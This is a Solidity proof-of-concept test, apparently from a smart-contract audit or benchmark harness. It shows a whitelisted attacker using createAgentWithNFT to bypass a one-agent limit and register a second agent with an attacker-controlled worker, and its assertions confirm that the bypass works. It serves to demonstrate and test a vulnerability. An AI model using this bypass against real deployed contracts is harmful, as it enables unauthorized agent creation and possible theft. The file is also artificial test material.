// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L12_r1 is ExhibitHarness {
    address internal attacker;
    address internal worker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        worker = address(0xBEEF);
        nft = new MockERC721();

        // Admin setup: configure NFT contract, whitelist attacker, mint NFTs.
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        // First agent creation through the whitelist path.
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            keccak256("project-1"),
            "base64Proposal1",
            address(0),
            "serverURL1",
            1
        );

        // Bypass: whitelisted user creates another agent via createAgentWithNFT,
        // assigning an attacker-controlled worker.
        bytes32 project2 = keccak256("project-2");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            project2,
            "base64Proposal2",
            worker,
            "serverURL2",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), project2, "second project not created");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "second NFT not marked used");
    }
}
